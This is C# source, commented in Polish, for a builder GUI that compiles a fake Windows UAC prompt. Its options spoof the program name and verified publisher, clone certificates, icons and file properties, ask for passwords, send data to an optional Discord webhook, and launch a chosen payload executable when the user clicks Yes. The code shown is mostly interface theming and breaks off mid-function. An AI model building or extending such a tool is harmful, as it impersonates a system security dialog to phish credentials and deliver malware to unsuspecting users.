// ==============================================================================
//  KOMPILATOR fake_uac
//  --------------------------------------------------------------------------
//  Okienko do kompilacji pliku fake_uac.cs z wygodnym ustawianiem:
//    - nazwa programu (pokazywana w okienku UAC)
//    - zweryfikowany wydawca
//    - pochodzenie pliku
//    - ikona w okienku UAC (PNG/JPG/ICO)
//    - ikona pliku .exe (ICO — ta w pasku zadań i w Eksploratorze)
//    - ukrycie programu w pasku zadań
//    - język (auto/pl/en), motyw (auto/light/dark), tryb koloru pasa (default/beta)
//    - liczba prób hasła
//  Zakładka "Zaawansowane":
//    - FALLBACK dla auto-wykrywania (gdy coś pójdzie nie tak w rejestrze/culture)
//      język, motyw, kolor pasa — używane tylko jeśli AUTO nie wykryje
//
//  Kompilator NIE zawiera kodu fake_uac — tylko go kompiluje z pliku fake_uac.cs
//  znajdującego się w TYM SAMYM folderze. Oryginał fake_uac.cs nigdy nie jest
//  zmieniany — podmianki idą do tymczasowej kopii w %TEMP%.
//
//  Kompilacja własna kompilatora:
//    csc /nologo /target:winexe /r:System.Windows.Forms.dll /r:System.Drawing.dll /r:System.dll /out:kompilator.exe kompilator.cs
// ==============================================================================

using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Drawing2D;
using System.Drawing.Imaging;
using System.IO;
using System.IO.Compression;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.RegularExpressions;
using System.Windows.Forms;
using Microsoft.Win32;

static class Program
{
    // ─── PANELE UI — GŁÓWNE ──────────────────────────────────────────────────
    static TextBox     txtProgName, txtPublisher, txtOrigin, txtOutputName;
    static TextBox     txtDialogIcon, txtExeIcon;
    static CheckBox    chkHideTaskbar;
    static CheckBox    chkConsentOnly;     // true = tylko przyciski Tak/Nie (bez pól logowania)
    static CheckBox    chkPasswordOnly;    // true = pyta tylko o hasło (login = aktualny user)
    static CheckBox    chkShowDomain;      // true = pokazuje "Domena: ..." pod polami
    static TextBox     txtDomainName;      // np. "PREZENTACJA", "KLASA3A", "TESTY"
    static TextBox     txtDiscordWebhook;  // opcjonalny URL webhooka Discord
    static CheckBox    chkBlokadaDanych;   // blokada danych osobistych (Wlaczona //TUTAJBLOKADA)
    static CheckBox    chkWrapProgName;    // true = zawijaj długą nazwę programu na nowe linie
    static CheckBox    chkCustomProgWrap;  // true = ręczne zawijanie nazwy programu (Enter = nowa linia)
    static TextBox     txtProgNameWrap;    // wieloliniowe pole dla ręcznego zawijania nazwy programu

    // ─── ZAKŁADKA POŁOŻENIE ─────────────────────────────────────────────
    static CheckBox      chkPosManual;      // true = użyj wartości X/Y poniżej; false = default
    static NumericUpDown numDialogH;        // manualna wysokość okna (gdy włączone)
    static NumericUpDown numOffsetX;        // przesunięcie od środka w poziomie (+= prawo)
    static NumericUpDown numOffsetY;        // przesunięcie od środka w pionie (+= dół)
    static ComboBox      cmbLangPos;        // 0=Default, 1=Oryginalny (VM), 2=Custom
    static NumericUpDown numLangX;          // odległość POL od prawej krawędzi
    static NumericUpDown numLangY;          // odległość POL od dolnej krawędzi
    static Panel         pnlPosCustom;      // ukryte dopóki checkbox manual nie jest zaznaczony
    static Panel         pnlLangCustom;     // ukryte dopóki cmbLangPos != 2

    // ─── ZAKŁADKA ODSTĘPY ─────────────────────────────────────────────────────
    static ComboBox    cmbSpacingPreset;   // 0=Bieżący, 1=Oryginalny UAC, 2=Customowy
    static NumericUpDown numSpcTopPad;
    static NumericUpDown numSpcAfterProgName;
    static NumericUpDown numSpcPubToOrigin;
    static NumericUpDown numSpcOriginToLink;
    static NumericUpDown numSpcLinkToPrompt;
    static NumericUpDown numSpcPromptHeight;
    static NumericUpDown numSpcLabelToField;
    static NumericUpDown numSpcFieldHeight;
    static NumericUpDown numSpcPassToDomain;
    static Panel         pnlCustomSpacings;  // widoczny tylko gdy cmbSpacingPreset=2
    static ComboBox    cmbPublisherType;   // 0 = Zweryfikowany wydawca (default), 1 = Wydawca (niezweryfikowany)
    static TextBox     txtPayloadExe;      // Ścieżka do własnego .exe uruchamianego po kliknięciu Tak
    static Panel       pnlPayloadBehavior; // widoczne tylko gdy wybrano txtPayloadExe
    static ComboBox    cmbPayloadBehavior; // zachowanie po kliknięciu Tak (0=Domyślne)
    static ComboBox    cmbExtractNameMode; // 0=sufiks, 1=prefiks, 2=własna nazwa przy kolizji
    static TextBox     txtExtractNameText; // tekst sufiksu/prefiksu/nazwy przy kolizji
    static ComboBox    cmbLang;            // 0=auto, 1=pl, 2=en
    static ComboBox    cmbTheme;           // 0=auto, 1=light, 2=dark
    static ComboBox    cmbTopColor;        // 0=default, 1=beta, 2=custom hex
    static TextBox     txtCustomTopHex;    // np. "#E7E7E7" — używane gdy cmbTopColor=2
    static Panel       pnlCustomHex;       // pole hex ukryte dopóki cmbTopColor != 2
    static NumericUpDown numAttempts;      // liczba prób zanim pokaże "DAŁBYŚ SIĘ NABRAĆ"
    static Label       lblStatus;
    static Button      btnCompile;
    static Button      btnHelp;
    static Button      btnSaveProfile;
    static Button      btnLoadProfile;
    static Button      btnUiLang;
    static Button      btnUiDark;
    static Form        mainFormRef;
    static TabControl  mainTabsRef;
    static bool        isUiEnglish     = false;
    static bool        isUiDark        = false;
    static bool        uiLangSwitching = false;
    static string      lastErrorSummary = null;
    static string      lastErrorReport  = null;
    static bool        SUPPRESS_ERROR_DIALOG = false;

    [DllImport("dwmapi.dll")]
    static extern int DwmSetWindowAttribute(IntPtr hwnd, int attr, ref int attrValue, int attrSize);

    [DllImport("uxtheme.dll", CharSet = CharSet.Unicode)]
    static extern int SetWindowTheme(IntPtr hwnd, string pszSubAppName, string pszSubIdList);

    static readonly HashSet<Control> uxThemeHooked = new HashSet<Control>();

    static void ApplyUxTheme(Control c, bool dark)
    {
        if (c == null) return;
        if (!uxThemeHooked.Contains(c))
        {
            uxThemeHooked.Add(c);
            c.HandleCreated += delegate(object s, EventArgs ev) { ApplyControlUxTheme((Control)s, isUiDark); };
        }
        if (c.IsHandleCreated)
            ApplyControlUxTheme(c, dark);
    }

    static void ApplyControlUxTheme(Control c, bool dark)
    {
        try
        {
            if (c is ComboBox)
                SetWindowTheme(c.Handle, dark ? "DarkMode_CFD" : "", null);
            else if (c is Panel || c is ListBox || c is TextBox || c is NumericUpDown)
                SetWindowTheme(c.Handle, dark ? "DarkMode_Explorer" : "Explorer", null);
            else if (c.GetType().Name.IndexOf("UpDown", StringComparison.OrdinalIgnoreCase) >= 0)
                SetWindowTheme(c.Handle, dark ? "DarkMode_Explorer" : "Explorer", null);
        } catch { }
    }

    class ThemedTabControl : TabControl
    {
        public Func<bool> IsDark = () => false;

        public ThemedTabControl()
        {
            SetStyle(ControlStyles.UserPaint | ControlStyles.AllPaintingInWmPaint |
                     ControlStyles.OptimizedDoubleBuffer | ControlStyles.ResizeRedraw, true);
        }

        protected override void OnPaintBackground(PaintEventArgs e) { }

        protected override void OnPaint(PaintEventArgs e)
        {
            bool dark = (IsDark != null && IsDark());
            Color bgOuter = dark ? Color.FromArgb(32, 32, 32) : Color.White;
            Color bgBody  = bgOuter;
            Color brd     = dark ? Color.FromArgb(68, 68, 68) : Color.FromArgb(204, 204, 204);

            using (SolidBrush br = new SolidBrush(bgOuter))
                e.Graphics.FillRectangle(br, ClientRectangle);

            Rectangle page = DisplayRectangle;
            Rectangle bodyRect = new Rectangle(
                Math.Max(0, page.X - 2),
                Math.Max(0, page.Y - 2),
                Math.Min(Width - Math.Max(0, page.X - 2) - 1, page.Width + 3),
                Math.Min(Height - Math.Max(0, page.Y - 2) - 1, page.Height + 3));

            using (SolidBrush bBody = new SolidBrush(bgBody))
                e.Graphics.FillRectangle(bBody, bodyRect);
            using (Pen p = new Pen(brd, 1))
                e.Graphics.DrawRectangle(p, bodyRect);

            for (int i = 0; i < TabCount; i++)
            {
                Rectangle tr = GetTabRect(i);
                bool sel = (i == SelectedIndex);
                Color bgTab = dark
                    ? (sel ? Color.FromArgb(46, 46, 46) : Color.FromArgb(36, 36, 36))
                    : (sel ? Color.White : Color.FromArgb(240, 240, 240));
                Color fgTab = dark
                    ? (sel ? Color.White : Color.FromArgb(182, 182, 182))
                    : (sel ? Color.Black : Color.FromArgb(72, 72, 72));

                Rectangle drawRect = sel
                    ? new Rectangle(tr.X, tr.Y, tr.Width - 1, Math.Max(4, bodyRect.Y - tr.Y + 1))
                    : new Rectangle(tr.X + 1, tr.Y + 2, tr.Width - 3, Math.Max(4, bodyRect.Y - tr.Y - 2));

                using (SolidBrush bt = new SolidBrush(bgTab))
                    e.Graphics.FillRectangle(bt, drawRect);
                using (Pen pt = new Pen(brd, 1))
                    e.Graphics.DrawRectangle(pt, drawRect.X, drawRect.Y, drawRect.Width - 1, drawRect.Height - (sel ? 0 : 1));

                if (sel)
                {
                    using (SolidBrush bConn = new SolidBrush(bgTab))
                        e.Graphics.FillRectangle(bConn, drawRect.X + 1, bodyRect.Y, Math.Max(1, drawRect.Width - 2), 2);
                    Color acc = dark ? Color.FromArgb(96, 205, 255) : Color.FromArgb(0, 103, 192);
                    using (SolidBrush ab = new SolidBrush(acc))
                        e.Graphics.FillRectangle(ab, drawRect.X + 1, drawRect.Y, Math.Max(1, drawRect.Width - 2), 2);
                }

                string txt = (i >= 0 && i < TabPages.Count) ? TabPages[i].Text : "";
                TextRenderer.DrawText(e.Graphics, txt, Font, drawRect, fgTab,
                    TextFormatFlags.HorizontalCenter | TextFormatFlags.VerticalCenter | TextFormatFlags.SingleLine);
            }
        }
    }

    class ThemedComboBox : ComboBox
    {
        public Func<bool> IsDark = () => false;
        private bool hovered = false;

        public ThemedComboBox()
        {
            FlatStyle = FlatStyle.Flat;
        }

        protected override void OnMouseEnter(EventArgs e) { base.OnMouseEnter(e); hovered = true; Invalidate(); }
        protected override void OnMouseLeave(EventArgs e) { base.OnMouseLeave(e); hovered = false; Invalidate(); }
        protected override void OnGotFocus(EventArgs e) { base.OnGotFocus(e); Invalidate(); }
        protected override void OnLostFocus(EventArgs e) { base.OnLostFocus(e); Invalidate(); }

        protected override void WndProc(ref Message m)
        {
            base.WndProc(ref m);
            if (m.Msg == 0x000F) // WM_PAINT
            {
                try
                {
                    bool dark = (IsDark != null && IsDark());
                    Color bg = dark ? Color.FromArgb(24, 24, 24) : Color.White;
                    Color btnBg = dark ? Color.FromArgb(40, 40, 40) : Color.FromArgb(242, 242, 242);
                    Color brd = (Focused || hovered)
                        ? (dark ? Color.FromArgb(96, 205, 255) : Color.FromArgb(0, 103, 192))
                        : (dark ? Color.FromArgb(78, 78, 78) : Color.FromArgb(182, 182, 182));
                    Color fg = Enabled
                        ? (dark ? Color.FromArgb(240, 240, 240) : Color.FromArgb(20, 20, 20))
                        : (dark ? Color.FromArgb(120, 120, 120) : Color.FromArgb(145, 145, 145));

                    using (Graphics g = Graphics.FromHwnd(Handle))
                    {
                        using (Pen pIn = new Pen(bg, 2))
                            g.DrawRectangle(pIn, 1, 1, Width - 3, Height - 3);

                        int bw = SystemInformation.VerticalScrollBarWidth;
                        Rectangle btnRect = new Rectangle(Width - bw - 1, 1, bw, Height - 2);
                        using (SolidBrush bBtn = new SolidBrush(btnBg))
                            g.FillRectangle(bBtn, btnRect);

                        g.SmoothingMode = SmoothingMode.AntiAlias;
                        float cx = btnRect.X + btnRect.Width / 2f;
                        float cy = btnRect.Y + btnRect.Height / 2f;
                        using (Pen pc = new Pen(fg, 1.5f))
                        {
                            pc.StartCap = LineCap.Round;
                            pc.EndCap = LineCap.Round;
                            g.DrawLines(pc, new PointF[] {
                                new PointF(cx - 3.8f, cy - 1.5f),
                                new PointF(cx, cy + 2.2f),
                                new PointF(cx + 3.8f, cy - 1.5f)
                            });
                        }

                        g.SmoothingMode = SmoothingMode.Default;
                        using (Pen pOut = new Pen(brd, 1))
                            g.DrawRectangle(pOut, 0, 0, Width - 1, Height - 1);
                    }
                } catch { }
            }
        }
    }

    static Panel WrapBordered(Control ctrl, Padding pad)
    {
        Panel wrap = new Panel();
        wrap.Location = ctrl.Location;
        wrap.Size = ctrl.Size;
        wrap.Padding = pad;
        wrap.Tag = "border_box";
        wrap.BackColor = Color.White;

        if (ctrl is TextBox) ((TextBox)ctrl).BorderStyle = BorderStyle.None;
        else if (ctrl is ListBox)
        {
            ListBox lb = (ListBox)ctrl;
            lb.BorderStyle = BorderStyle.None;
            lb.IntegralHeight = false;
        }
        else if (ctrl is NumericUpDown) ((NumericUpDown)ctrl).BorderStyle = BorderStyle.None;

        ctrl.Location = Point.Empty;
        ctrl.Dock = DockStyle.Fill;
        wrap.Controls.Add(ctrl);

        wrap.Paint += delegate(object s, PaintEventArgs pe)
        {
            bool dark = isUiDark;
            Color brd = ctrl.Focused
                ? (dark ? Color.FromArgb(96, 205, 255) : Color.FromArgb(0, 103, 192))
                : (dark ? Color.FromArgb(78, 78, 78) : Color.FromArgb(182, 182, 182));
            using (Pen p = new Pen(brd, 1))
                pe.Graphics.DrawRectangle(p, 0, 0, wrap.Width - 1, wrap.Height - 1);
        };
        wrap.Click += delegate(object s, EventArgs ev) { try { ctrl.Focus(); } catch { } };
        ctrl.GotFocus += delegate(object s, EventArgs ev) { wrap.Invalidate(); };
        ctrl.LostFocus += delegate(object s, EventArgs ev) { wrap.Invalidate(); };
        return wrap;
    }

    static bool DetectWindowsDarkTheme()
    {
        try
        {
            using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Themes\Personalize"))
            {
                if (key != null)
                {
                    object v = key.GetValue("AppsUseLightTheme");
                    if (v is int) return ((int)v == 0);
                }
            }
        } catch { }
        return false;
    }

    static void ApplyDwmTitleBar(Form frm, bool dark)
    {
        if (frm == null || !frm.IsHandleCreated) return;
        try
        {
            int val = dark ? 1 : 0;
            if (DwmSetWindowAttribute(frm.Handle, 20, ref val, 4) != 0)
                DwmSetWindowAttribute(frm.Handle, 19, ref val, 4);
        } catch { }
    }

    static void ApplyUiTheme(bool dark)
    {
        isUiDark = dark;
        if (mainFormRef != null)
        {
            ApplyDwmTitleBar(mainFormRef, dark);
            ApplyThemeRecursive(mainFormRef, dark);
            if (mainTabsRef != null) mainTabsRef.Invalidate();
            if (btnUiDark != null) btnUiDark.Invalidate();
        }
    }

    static void ApplyThemeRecursive(Control root, bool dark)
    {
        if (root == null) return;
        Color bgMain   = dark ? Color.FromArgb(32, 32, 32)  : Color.White;
        Color bgCard   = dark ? Color.FromArgb(42, 46, 54)  : Color.FromArgb(247, 249, 252);
        Color bgInput  = dark ? Color.FromArgb(24, 24, 24)  : Color.White;
        Color bgSecBtn = dark ? Color.FromArgb(52, 52, 52)  : Color.FromArgb(238, 238, 238);
        Color brdBtn   = dark ? Color.FromArgb(78, 78, 78)  : Color.FromArgb(190, 190, 190);
        Color fgMain   = dark ? Color.FromArgb(240, 240, 240): Color.FromArgb(20, 20, 20);
        Color fgMuted  = dark ? Color.FromArgb(170, 170, 170): Color.Gray;
        Color fgAccent = dark ? Color.FromArgb(96, 205, 255): Color.FromArgb(0, 103, 192);

        string tag = root.Tag as string;

        if (root is Form || root is TabPage)
        {
            root.BackColor = bgMain;
            root.ForeColor = fgMain;
        }
        else if (root is TabControl)
        {
            root.BackColor = bgMain;
            root.ForeColor = fgMain;
        }
        else if (root is Panel)
        {
            if (tag == "border_box")
            {
                root.BackColor = bgInput;
                root.ForeColor = fgMain;
                root.Invalidate();
            }
            else if (tag == "info_box")
            {
                root.BackColor = bgCard;
                root.ForeColor = fgMain;
                root.Invalidate();
            }
            else
            {
                root.BackColor = bgMain;
                root.ForeColor = fgMain;
                ApplyUxTheme(root, dark);
            }
        }
        else if (root is TextBox || root is NumericUpDown || root is ListBox || root is ComboBox)
        {
            root.BackColor = bgInput;
            root.ForeColor = fgMain;
            if (root is ComboBox)
            {
                ((ComboBox)root).FlatStyle = FlatStyle.Flat;
                ((ComboBox)root).Invalidate();
            }
            ApplyUxTheme(root, dark);
        }
        else if (root is Button)
        {
            Button b = (Button)root;
            if (b == btnCompile || tag == "primary_btn")
            {
                b.BackColor = dark ? Color.FromArgb(0, 110, 205) : Color.FromArgb(0, 103, 192);
                b.ForeColor = Color.White;
                b.FlatStyle = FlatStyle.Flat;
                b.FlatAppearance.BorderSize = 0;
            }
            else
            {
                b.BackColor = bgSecBtn;
                b.ForeColor = fgMain;
                b.FlatStyle = FlatStyle.Flat;
                b.FlatAppearance.BorderSize = 1;
                b.FlatAppearance.BorderColor = brdBtn;
            }
        }
        else if (root is CheckBox)
        {
            root.BackColor = bgMain;
            root.ForeColor = fgMain;
        }
        else if (root is Label)
        {
            if (tag == "info_box")
            {
                root.BackColor = bgCard;
                root.ForeColor = fgMain;
                root.Invalidate();
            }
            else if (tag == "accent")
            {
                root.BackColor = bgMain;
                root.ForeColor = fgAccent;
            }
            else if (tag == "muted")
            {
                root.BackColor = bgMain;
                root.ForeColor = fgMuted;
            }
            else if (tag == "status")
            {
                root.BackColor = bgMain;
                if (root.ForeColor.G > 100 && root.ForeColor.R < 50 && root.ForeColor.B < 50)
                    root.ForeColor = dark ? Color.FromArgb(100, 220, 120) : Color.FromArgb(0, 128, 0);
                else if (root.ForeColor.R > 160 && root.ForeColor.G < 60 && root.ForeColor.B < 60)
                    root.ForeColor = dark ? Color.FromArgb(255, 110, 110) : Color.FromArgb(200, 0, 0);
                else
                    root.ForeColor = fgMuted;
            }
            else
            {
                root.BackColor = bgMain;
                root.ForeColor = fgMain;
            }
        }
        else
        {
            ApplyUxTheme(root, dark);
        }

        foreach (Control child in root.Controls)
            ApplyThemeRecursive(child, dark);
    }

    static void PaintThemeToggleGlyph(Graphics g, Rectangle r, bool dark)
    {
        try
        {
            g.SmoothingMode = SmoothingMode.AntiAlias;
            float cx = r.Width / 2f;
            float cy = r.Height / 2f;
            if (dark)
            {
                // Gdy tryb ciemny jest aktywny → rysuj jasne słoneczko (klik przełączy na jasny)
                Color col = Color.FromArgb(255, 215, 90);
                using (SolidBrush br = new SolidBrush(col))
                    g.FillEllipse(br, cx - 3.6f, cy - 3.6f, 7.2f, 7.2f);
                using (Pen p = new Pen(col, 1.4f))
                {
                    p.StartCap = LineCap.Round;
                    p.EndCap = LineCap.Round;
                    for (int i = 0; i < 8; i++)
                    {
                        double ang = i * Math.PI / 4.0;
                        float x1 = cx + (float)(Math.Cos(ang) * 5.2);
                        float y1 = cy + (float)(Math.Sin(ang) * 5.2);
                        float x2 = cx + (float)(Math.Cos(ang) * 7.2);
                        float y2 = cy + (float)(Math.Sin(ang) * 7.2);
                        g.DrawLine(p, x1, y1, x2, y2);
                    }
                }
            }
            else
            {
                // Gdy tryb jasny jest aktywny → rysuj księżyc (klik przełączy na ciemny)
                Color col = Color.FromArgb(55, 65, 85);
                using (GraphicsPath moon = new GraphicsPath())
                {
                    moon.AddEllipse(cx - 5.5f, cy - 5.5f, 11f, 11f);
                    using (Region reg = new Region(moon))
                    using (GraphicsPath cut = new GraphicsPath())
                    {
                        cut.AddEllipse(cx - 1.5f, cy - 7.0f, 10f, 10f);
                        reg.Exclude(cut);
                        using (SolidBrush br = new SolidBrush(col))
                            g.FillRegion(br, reg);
                    }
                }
            }
        } catch { }
    }
    static List<Action<bool>> uiLangUpdaters = new List<Action<bool>>();
    static List<Action>       uiRelayouts    = new List<Action>();

    static string S(string pl, string en) { return isUiEnglish ? en : pl; }

    static void RegText(Control c, string pl, string en)
    {
        if (c == null) return;
        uiLangUpdaters.Add(delegate(bool enMode)
        {
            try { c.Text = enMode ? en : pl; } catch { }
        });
    }

    static void RegComboItems(ComboBox cmb, string[] plItems, string[] enItems)
    {
        if (cmb == null) return;
        uiLangUpdaters.Add(delegate(bool enMode)
        {
            try
            {
                string[] items = enMode ? enItems : plItems;
                int idx = cmb.SelectedIndex;
                uiLangSwitching = true;
                try
                {
                    cmb.BeginUpdate();
                    cmb.Items.Clear();
                    foreach (string it in items) cmb.Items.Add(it);
                    if (idx >= 0 && idx < cmb.Items.Count) cmb.SelectedIndex = idx;
                    else if (cmb.Items.Count > 0) cmb.SelectedIndex = 0;
                    cmb.EndUpdate();
                }
                finally { uiLangSwitching = false; }

                using (Graphics gTmp = cmb.CreateGraphics())
                {
                    int maxW = cmb.Width;
                    foreach (string it in items)
                    {
                        int w = (int)gTmp.MeasureString(it, cmb.Font).Width + 30;
                        if (w > maxW) maxW = w;
                    }
                    cmb.DropDownWidth = maxW;
                }
            }
            catch { }
        });
    }

    static void ApplyUiLanguage(bool enMode)
    {
        isUiEnglish = enMode;
        if (btnUiLang != null) btnUiLang.Text = enMode ? "EN" : "PL";
        foreach (Action<bool> upd in uiLangUpdaters)
        {
            try { upd(enMode); } catch { }
        }
        foreach (Action rel in uiRelayouts)
        {
            try { rel(); } catch { }
        }
    }

    // ─── PANELE UI — GOTOWE PRESETY ───────────────────────────────────────────
    static ComboBox      cmbUiPreset;      // Preset 2 (oryginalne UAC — jedyny preset)

    // ─── PANELE UI — CERTYFIKAT ───────────────────────────────────────────────
    static CheckBox      chkShowCertLink;
    static CheckBox      chkPropsEnabled;
    static TextBox       txtPropFileDesc;
    static TextBox       txtPropCompany;
    static TextBox       txtPropProductName;
    static TextBox       txtPropFileVersion;
    static TextBox       txtPropProductVersion;
    static TextBox       txtPropCopyright;
    static TextBox       txtPropComments;
    static CheckBox      chkPropSetDates;
    static TextBox       txtPropDateCreated;
    static TextBox       txtPropDateModified;
    static Panel         pnlCertBody;
    static ListBox       lstCertPurposes;
    static TextBox       txtCertPurposeAdd;
    static TextBox       txtCertIssuedTo;
    static TextBox       txtCertIssuedBy;
    static TextBox       txtCertValidFrom;
    static TextBox       txtCertValidTo;
    static TextBox       txtCertRootCa;
    static TextBox       txtCertStatus;
    static ListBox       lstCertDetails;
    static TextBox       txtDetField;
    static TextBox       txtDetValue;
    static TextBox       txtDetFull;
    static List<string[]> certDetailRows;
    static bool          certDetailsModified = false;
    static bool          isLoadingCertRow    = false;
    static Action        refreshCertUiAction;
    static Action        refreshCertDetailsUi;
    static string        clonedCertChainNodes = "";

    // ─── PANELE UI — TIMING ───────────────────────────────────────────────────
    static ComboBox      cmbBlinkMode;     // 0=domyślny (160 ms), 1=własny (ms)
    static NumericUpDown numBlinkMs;       // czas zniknięcia okna po złym haśle (ms)
    static Panel         pnlBlinkCustom;   // ukryte dopóki cmbBlinkMode != 1
    static ComboBox      cmbCertDelayMode; // 0=domyślny (220 ms), 1=własny (ms)
    static NumericUpDown numCertDelayMs;   // opóźnienie otwarcia okna certyfikatu (ms)
    static Panel         pnlCertDelayCustom; // ukryte dopóki cmbCertDelayMode != 1
    static NumericUpDown numSoundDelayMs;  // opóźnienie dźwięku UAC (ms — domyślnie 850)
    static NumericUpDown numOpenDelayMs;   // opóźnienie otwarcia programu (ms — domyślnie 0)
    static NumericUpDown numCloseDelayMs;  // opóźnienie zamknięcia programu (ms — domyślnie 0)
    static NumericUpDown numAltF4DelayMs;  // opóźnienie zamknięcia po Alt+F4 (ms — domyślnie 100)
    static NumericUpDown numDialogShowDelayMs; // opóźnienie pojawienia się okna UAC na tle (ms — domyślnie 0)
    static NumericUpDown numLaunchDelayMs; // opóźnienie odpalenia payloadu po kliknięciu Tak (ms — domyślnie 0)
    static NumericUpDown numAutoCloseSec;  // auto-zamknięcie po bezczynności (s — 0 = wyłączone)
    static Panel         pnlTimingExtra;   // panel na opóźnienia dźwięku / otwarcia / zamknięcia

    // ─── ZAKŁADKA TEKSTY I WYGLĄD ─────────────────────────────────────────────
    static TextBox       txtCustomQuestion;
    static TextBox       txtCustomYesLabel;
    static TextBox       txtCustomNoLabel;
    static TextBox       txtCustomErrorMsg;
    static TextBox       txtCustomDetailsLink;
    static NumericUpDown numDialogWidth;
    static CheckBox      chkCustomOverlayAlpha;
    static NumericUpDown numOverlayAlpha;
    static TextBox       txtCustomAccentHex;
    class ColorSlot { public string CodeVar; public string ProfKey; public TextBox Box; }
    static System.Collections.Generic.List<ColorSlot> customColorSlots = new System.Collections.Generic.List<ColorSlot>();
    static ComboBox      cmbUacSoundMode;  // 0=domyślny, 1=własny .wav, 2=brak
    static TextBox       txtCustomWavPath;
    static Panel         pnlCustomWav;

    // ─── KLONOWANIE I SZYBKIE AKCJE ───────────────────────────────────────────
    static CheckBox      chkCloneIcon;
    static CheckBox      chkCloneCert;
    static CheckBox      chkCloneProps;
    static Button        btnRunLastExe;
    static Button        btnOpenOutFolder;
    static string        lastCompiledExePath = "";

    // ─── PANELE UI — ZAAWANSOWANE ────────────────────────────────────────────
    static ComboBox    cmbFbLang;          // 0=pl, 1=en   (gdy auto-wykrywanie języka padnie)
    static ComboBox    cmbFbTheme;         // 0=light, 1=dark (gdy auto-wykrywanie motywu padnie)
    static ComboBox    cmbFbTopColor;      // 0=default, 1=beta, 2=custom hex
    static TextBox     txtFbCustomTopHex;  // np. "#E7E7E7" — używane gdy cmbFbTopColor=2
    static Panel       pnlFbCustomHex;     // pole hex ukryte dopóki cmbFbTopColor != 2
    static ComboBox    cmbFbPayloadErr;    // 0=ciche zamknięcie, 1=pokaż komunikat błędu
    static ComboBox    cmbCompilerSource;  // 0=Systemowy z Windows (domyślnie), 1=Wbudowany (/kompilator)
    static bool        switchingCompilerCombo = false;
    static bool        isRetryingBuiltIn      = false;

    // ─── ŚCIEŻKI I ROZPAKOWANIE PRZENOŚNYCH ZASOBÓW ───────────────────────────
    static bool   OVERWRITE_EMBEDDED_ON_START = false; // ustawiane przez "Kompiluj cały projekt.exe"
    static string FOLDER;     // folder kompilatora
    static string ASSET_DIR;  // folder z rozpakowanym fake_uac.cs / uac.wav (domyślnie FOLDER)
    static string SOURCE_CS;  // ścieżka do fake_uac.cs
    static string SYS_CSC = @"C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe";
    static string CSC     = @"C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe";

    static string ExtractBuiltInCompiler()
    {
        Assembly asm = Assembly.GetExecutingAssembly();
        const string prefix = "builtin_csc_gz__";
        List<string> resNames = new List<string>();
        foreach (string r in asm.GetManifestResourceNames())
        {
            if (r.StartsWith(prefix, StringComparison.OrdinalIgnoreCase))
                resNames.Add(r);
        }

        string targetRoot = Path.Combine(string.IsNullOrEmpty(FOLDER) ? Path.GetDirectoryName(Application.ExecutablePath) : FOLDER, "kompilator");
        try
        {
            Directory.CreateDirectory(targetRoot);
            Directory.CreateDirectory(Path.Combine(targetRoot, "1033"));
        }
        catch
        {
            targetRoot = Path.Combine(Path.GetTempPath(), "uac_builtin_kompilator");
            Directory.CreateDirectory(targetRoot);
            Directory.CreateDirectory(Path.Combine(targetRoot, "1033"));
        }

        if (resNames.Count > 0)
        {
            foreach (string res in resNames)
            {
                string rel = res.Substring(prefix.Length).Replace("__", Path.DirectorySeparatorChar.ToString());
                if (string.IsNullOrEmpty(rel)) continue;
                string dest = Path.Combine(targetRoot, rel);
                string parentDir = Path.GetDirectoryName(dest);
                if (!string.IsNullOrEmpty(parentDir) && !Directory.Exists(parentDir))
                    Directory.CreateDirectory(parentDir);

                if (!File.Exists(dest) || new FileInfo(dest).Length == 0)
                {
                    using (Stream rs = asm.GetManifestResourceStream(res))
                    {
                        if (rs == null) continue;
                        using (GZipStream gz = new GZipStream(rs, CompressionMode.Decompress))
                        using (FileStream fs = new FileStream(dest, FileMode.Create, FileAccess.Write))
                        {
                            byte[] buf = new byte[65536];
                            int n;
                            while ((n = gz.Read(buf, 0, buf.Length)) > 0)
                                fs.Write(buf, 0, n);
                        }
                    }
                }
            }
        }
        else
        {
            // Awaryjny fallback developerski (gdy skompilowano kompilator.cs ręcznie bez zasobów builtin_csc_gz__*)
            string[] srcCandidates = new string[] {
                Path.Combine(FOLDER ?? "", "Microsoft CSC"),
                (FOLDER != null && Directory.GetParent(FOLDER) != null) ? Path.Combine(Directory.GetParent(FOLDER).FullName, "Microsoft CSC") : "",
                @"C:\Windows\Microsoft.NET\Framework\v4.0.30319"
            };
            string donor = null;
            foreach (string cand in srcCandidates)
            {
                if (!string.IsNullOrEmpty(cand) && File.Exists(Path.Combine(cand, "csc.exe")))
                { donor = cand; break; }
            }
            if (donor != null)
            {
                string[] files = new string[] {
                    "csc.exe", "csc.exe.config", "csc.rsp", "cvtres.exe", "cvtres.exe.config", "alink.dll",
                    @"1033\cscui.dll", @"1033\CvtResUI.dll", @"1033\alinkui.dll"
                };
                foreach (string f in files)
                {
                    string sp = Path.Combine(donor, f);
                    string dp = Path.Combine(targetRoot, f);
                    if (File.Exists(sp) && !File.Exists(dp))
                    {
                        string pd = Path.GetDirectoryName(dp);
                        if (!string.IsNullOrEmpty(pd) && !Directory.Exists(pd)) Directory.CreateDirectory(pd);
                        File.Copy(sp, dp, false);
                    }
                }
            }
        }

        string cscOut = Path.Combine(targetRoot, "csc.exe");
        if (!File.Exists(cscOut))
            throw new Exception(S(
                "Nie udało się wypakować wbudowanego kompilatora do:\n" + cscOut,
                "Failed to extract built-in compiler to:\n" + cscOut));
        return cscOut;
    }

    static bool SwitchToBuiltInCompiler(bool showStatus)
    {
        try
        {
            string unpacked = ExtractBuiltInCompiler();
            CSC = unpacked;
            if (cmbCompilerSource != null && cmbCompilerSource.SelectedIndex != 1)
            {
                switchingCompilerCombo = true;
                try { cmbCompilerSource.SelectedIndex = 1; }
                finally { switchingCompilerCombo = false; }
            }
            if (showStatus && lblStatus != null)
            {
                lblStatus.ForeColor = isUiDark ? Color.FromArgb(100, 220, 120) : Color.FromArgb(0, 128, 0);
                lblStatus.Cursor = Cursors.Default;
                lblStatus.Text = S(
                    "Wypakowano i ustawiono wbudowany kompilator:\n" + unpacked,
                    "Extracted and activated built-in compiler:\n" + unpacked);
            }
            return true;
        }
        catch (Exception ex)
        {
            if (showStatus && lblStatus != null)
            {
